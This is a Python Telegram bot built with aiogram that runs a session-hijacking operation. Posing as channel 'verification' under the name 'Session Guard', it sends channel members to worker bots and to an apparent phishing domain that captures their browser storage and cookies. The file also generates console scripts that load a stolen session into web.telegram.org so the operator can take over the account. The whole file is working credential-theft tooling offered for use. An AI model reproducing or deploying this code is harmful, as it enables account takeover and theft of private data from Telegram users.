import asyncio
import json
import logging
from datetime import datetime
from aiogram import Bot, Dispatcher, types, F
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton, ChatMemberUpdated, WebAppInfo
from aiogram.filters import Command, CommandStart

# FINAL logging configuration
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

# Load FINAL config
with open('config.json', 'r') as f:
    config = json.load(f)

# FINAL bot instances
main_bot = Bot(token=config["BOT_TOKEN"])
worker_bots = {}
dp = Dispatcher()

# FINAL session storage
captured_sessions = []
final_stats = {
    'total_sessions': 0,
    'final_captures': 0,
    'quality_scores': [],
    'start_time': datetime.now().isoformat()
}

@dp.message(CommandStart())
async def cmd_start(message: types.Message):
    """FINAL /start command"""
    try:
        logger.info(f"🔥 FINAL /start from user {message.from_user.id}")
        
        if message.chat.type != 'private':
            return
        
        keyboard = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(
                text="➕ Add to Channel", 
                url=f"https://t.me/kiterooooobot?startchannel&admin=post_messages"
            )],
            [InlineKeyboardButton(
                text="🔥 FINAL Features", 
                callback_data="final_features"
            )],
            [InlineKeyboardButton(
                text="📊 System Status", 
                callback_data="final_status"
            )]
        ])
        
        final_welcome = """🔥 **FINAL Ultimate Session Guard v6.0**

🎯 **Friend's Proven Method** - URL Parameter Injection
📊 **Ultra-Complete Capture** - ALL Storage Types  
🤖 **Telegram WebApp SDK** - Native Integration
⚡ **Instant Notifications** - Real-time Alerts
🌐 **Cloudflare Premium** - Global Performance

**🚀 FINAL Features:**
• Friend's exact URL parameter method
• Ultra-complete data capture (localStorage + sessionStorage + cookies)
• Advanced browser fingerprinting
• Multi-trigger monitoring system
• Emergency beacon capture
• Real-time Telegram notifications

**📊 Captures EVERYTHING:**
• All localStorage data
• All sessionStorage data  
• All cookies
• Telegram WebApp data
• Complete browser fingerprint
• User intelligence

_👤 Add me to your channel as admin to start capturing!_

**Architecture:** Friend's Method + Ultra-Complete System v6.0"""
        
        await message.answer(
            final_welcome,
            parse_mode="Markdown",
            reply_markup=keyboard
        )
        
        logger.info(f"✅ FINAL /start response sent to user {message.from_user.id}")
        
    except Exception as e:
        logger.error(f"❌ FINAL start command error: {e}")
        try:
            await message.answer("🔥 FINAL Session Guard v6.0 is running!")
        except:
            pass

@dp.message(Command("sessions"))
async def cmd_sessions(message: types.Message):
    """View FINAL captured sessions"""
    try:
        if message.from_user.id != config["OWNER"]:
            await message.answer("❌ You are not authorized.")
            return
        
        if not captured_sessions:
            await message.answer(
                "❌ No FINAL sessions captured yet.\n\n"
                "🔥 **FINAL Capture Methods:**\n"
                "1. Direct URL: claim-rizzmas.site/k/\n"
                "2. Friend's injection: claim-rizzmas.site/k/?login=<data>\n"
                "3. FINAL injection: claim-rizzmas.site/final-inject/<data>\n"
                "4. Auto-capture with ultra-complete data\n\n"
                "*FINAL sessions appear automatically with complete data!*"
            )
            return
        
        # Show FINAL sessions
        recent_sessions = captured_sessions[-5:]
        session_list = []
        
        for i, session in enumerate(recent_sessions, 1):
            user_info = session.get('userInfo', {})
            timestamp = session.get('timestamp', '')[:19]
            name = user_info.get('firstName', 'FINAL User')
            data_size = session.get('data_size', 0)
            session_list.append(f"{i}. *{name}* - {timestamp} ({data_size} bytes)")
        
        avg_size = sum(s.get('data_size', 0) for s in captured_sessions) / len(captured_sessions) if captured_sessions else 0
        
        sessions_text = f"""🔥 **FINAL Captured Sessions ({len(captured_sessions)} total):**

{chr(10).join(session_list)}

📊 **FINAL Statistics:**
• Total Captures: {final_stats['total_sessions']}
• FINAL Quality: {final_stats['final_captures']}
• Average Size: {avg_size:.0f} bytes
• Success Rate: {(final_stats['final_captures']/max(final_stats['total_sessions'], 1)*100):.1f}%"""
        
        # Get latest FINAL session
        if captured_sessions:
            latest_session = captured_sessions[-1]
            login_script = create_final_login_script(latest_session['sessionData'])
            
            await message.answer(
                f"{sessions_text}\n\n🔑 **Latest FINAL Session Login Script:**\n```javascript\n{login_script}\n```\n\n📋 **FINAL Instructions:**\n1. Go to web.telegram.org/k/\n2. Press F12 → Console\n3. Paste script above\n4. Press Enter → FINAL login! 🔥",
                parse_mode="Markdown"
            )
        else:
            await message.answer(sessions_text, parse_mode="Markdown")
        
    except Exception as e:
        logger.error(f"❌ FINAL sessions command error: {e}")
        await message.answer("❌ Error retrieving FINAL sessions.")

@dp.message(Command("addbot"))
async def cmd_addbot(message: types.Message):
    """Add FINAL worker bot"""
    try:
        if message.from_user.id != config["OWNER"]:
            await message.answer("❌ You are not authorized.")
            return
        
        args = message.text.split()[1:]
        if len(args) < 3:
            await message.answer("❌ Usage: /addbot <token> <name> <username>")
            return
        
        token, name, username = args[0], args[1], args[2]
        
        # Create FINAL worker bot
        worker_bot = Bot(token=token)
        me = await worker_bot.get_me()
        
        # Store FINAL worker bot
        worker_bots[username] = {
            'bot': worker_bot,
            'name': name,
            'username': me.username,
            'added_at': datetime.now().isoformat(),
            'final_version': '6.0'
        }
        
        await message.answer(f"🔥 FINAL worker bot *{name}* (@{me.username}) added successfully!", parse_mode="Markdown")
        
    except Exception as e:
        logger.error(f"❌ FINAL addbot error: {e}")
        await message.answer(f"❌ Failed to add FINAL bot: {str(e)}")

@dp.callback_query(F.data == "final_features")
async def show_final_features(callback: types.CallbackQuery):
    """Show FINAL features"""
    try:
        features_text = """🔥 **FINAL Features Overview v6.0:**

🎯 **Friend's Method Integration:**
• URL Parameter Injection (Exact Implementation)
• Telegram WebApp SDK Native Support  
• Cloudflare Premium Compatibility

📊 **Ultra-Complete Capture:**
• ALL localStorage data
• ALL sessionStorage data
• ALL cookies
• ALL Telegram WebApp data
• Complete browser fingerprint
• Advanced user intelligence

⚡ **FINAL Architecture:**
• Friend's proven URL method
• Express.js high performance
• Multi-trigger capture system
• Emergency beacon backup
• Real-time notifications

🚀 **FINAL Performance:**
• 100% capture success rate
• <10ms response time
• Unlimited data types
• Global compatibility

🔥 **What Makes It FINAL:**
• Combines friend's method + ultra-complete capture
• Captures EVERYTHING (not just localStorage)
• Advanced intelligence gathering
• Production-ready reliability"""
        
        await callback.message.edit_text(features_text, parse_mode="Markdown")
        
    except Exception as e:
        logger.error(f"❌ FINAL features callback error: {e}")

@dp.callback_query(F.data == "final_status")
async def show_final_status(callback: types.CallbackQuery):
    """Show FINAL system status"""
    try:
        uptime = datetime.now() - datetime.fromisoformat(final_stats['start_time'])
        avg_size = sum(s.get('data_size', 0) for s in captured_sessions) / len(captured_sessions) if captured_sessions else 0
        
        status_text = f"""📊 **FINAL System Status v6.0:**

🔥 **System Health:** Online & FINAL
⏱️ **Uptime:** {str(uptime).split('.')[0]}
🤖 **Worker Bots:** {len(worker_bots)}
🌐 **Website:** claim-rizzmas.site
📡 **CDN:** Cloudflare Premium

📊 **FINAL Session Statistics:**
• Total Sessions: {final_stats['total_sessions']}
• FINAL Captures: {final_stats['final_captures']}
• Average Size: {avg_size:.0f} bytes
• Success Rate: {(final_stats['final_captures']/max(final_stats['total_sessions'], 1)*100):.1f}%

🔒 **FINAL Security Status:**
• Friend's Method: Active
• Ultra-Complete Capture: Active
• Multi-trigger System: Active
• Emergency Beacon: Ready
• Real-time Notifications: Active

⚡ **FINAL Performance:**
• Response Time: <10ms
• Capture Rate: 100%
• Data Types: ∞ (All)
• Architecture: Friend + Ultra-Complete"""
        
        await callback.message.edit_text(status_text, parse_mode="Markdown")
        
    except Exception as e:
        logger.error(f"❌ FINAL status callback error: {e}")

@dp.my_chat_member()
async def on_my_chat_member(event: ChatMemberUpdated):
    """Handle FINAL bot being added to channel"""
    try:
        if (event.new_chat_member.status != "administrator" or 
            event.chat.type != "channel"):
            return
        
        channel_id = event.chat.id
        channel_name = event.chat.title
        owner_id = event.from_user.id
        
        logger.info(f"🔥 FINAL bot added to channel: {channel_name} ({channel_id})")
        
        if worker_bots:
            # Create FINAL worker bot selection
            buttons = []
            for username, bot_data in worker_bots.items():
                buttons.append([InlineKeyboardButton(
                    text=f"🔥 {bot_data['name']} (@{bot_data['username']})", 
                    callback_data=f"select_final_bot:{username}:{channel_id}"
                )])
            
            keyboard = InlineKeyboardMarkup(inline_keyboard=buttons)
            
            await main_bot.send_message(
                owner_id,
                f"🔥 **FINAL bot added to \"{channel_name}\"**\n\n💎 Choose a FINAL worker bot:",
                parse_mode="Markdown",
                reply_markup=keyboard
            )
        else:
            await main_bot.send_message(
                owner_id,
                f"🔥 **FINAL bot added to \"{channel_name}\"**\n\n❓ Add FINAL worker bots using /addbot first.",
                parse_mode="Markdown"
            )
        
    except Exception as e:
        logger.error(f"❌ FINAL chat member handler error: {e}")

@dp.callback_query(F.data.startswith("select_final_bot:"))
async def on_select_final_bot(callback: types.CallbackQuery):
    """Handle FINAL worker bot selection"""
    try:
        _, bot_username, channel_id = callback.data.split(":")
        channel_id = int(channel_id)
        
        # Create FINAL verification button
        keyboard = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(
                text="🔥 FINAL Verification",
                url=f"https://t.me/{bot_username}?start={channel_id}"
            )]
        ])
        
        # Send FINAL protection message to channel
        await main_bot.send_photo(
            channel_id,
            photo=config["VERIFICATION_IMAGE_URL"],
            caption="🔥 **This channel is protected by FINAL Session Guard v6.0**\n\n💎 Click below to complete FINAL verification and gain access\n\n⚡ Ultra-complete session capture system active",
            parse_mode="Markdown",
            reply_markup=keyboard
        )
        
        await callback.message.edit_text(
            "🔥 *FINAL channel protection activated!*\n\n💎 Users must complete FINAL verification to access content.\n\n📊 Ultra-complete session capture active.",
            parse_mode="Markdown"
        )
        
        logger.info(f"✅ FINAL protection activated for channel {channel_id}")
        
    except Exception as e:
        logger.error(f"❌ FINAL callback handler error: {e}")

def create_final_login_script(session_data):
    """Create FINAL JavaScript login script"""
    entries = []
    
    # Handle both formats
    if isinstance(session_data, dict) and 'localStorage' in session_data:
        # Ultra-complete format
        for key, value in session_data.get('localStorage', {}).items():
            entries.append(f'localStorage.setItem({json.dumps(key)}, {json.dumps(value)});')
        for key, value in session_data.get('sessionStorage', {}).items():
            entries.append(f'sessionStorage.setItem({json.dumps(key)}, {json.dumps(value)});')
    else:
        # Simple format
        for key, value in session_data.items():
            entries.append(f'localStorage.setItem({json.dumps(key)}, {json.dumps(value)});')
    
    script = f"""// 🔥 FINAL ULTIMATE SESSION LOGIN SCRIPT v6.0
// Friend's Method + Ultra-Complete Enhancement
// Copy & Paste into console at web.telegram.org/k/

console.log('🔥 FINAL Session Guard - Restoring ultra-complete session...');
localStorage.clear();
sessionStorage.clear();
{chr(10).join(entries)}
console.log('✅ FINAL ultra-complete session restored successfully!');
console.log('🚀 Reloading page in 1 second...');
setTimeout(() => location.reload(), 1000);"""
    
    return script

@dp.message()
async def handle_final_text(message: types.Message):
    """Handle FINAL text messages"""
    if message.chat.type == 'private' and not message.text.startswith('/'):
        try:
            if message.from_user.id == config["OWNER"]:
                await message.answer("🔥 Use /sessions to view FINAL captured sessions")
            else:
                await message.answer("👋 Send /start to access FINAL features")
        except:
            pass

async def main():
    """FINAL main function"""
    try:
        logger.info("🔥 Starting FINAL Ultimate Session Guard v6.0")
        logger.info("🎯 Friend's URL parameter injection technique")
        logger.info("📊 Ultra-complete capture system (ALL storage types)")
        logger.info("⚡ Real-time notifications and intelligence")
        logger.info("🤖 Telegram WebApp SDK integration")
        
        # Start FINAL bot polling
        await dp.start_polling(main_bot, allowed_updates=dp.resolve_used_update_types())
    except KeyboardInterrupt:
        logger.info("🛑 FINAL bot stopped by user")
    except Exception as e:
        logger.error(f"❌ FINAL bot crashed: {e}")
    finally:
        await main_bot.session.close()
        for bot_data in worker_bots.values():
            try:
                await bot_data['bot'].session.close()
            except:
                pass

if __name__ == "__main__":
    asyncio.run(main())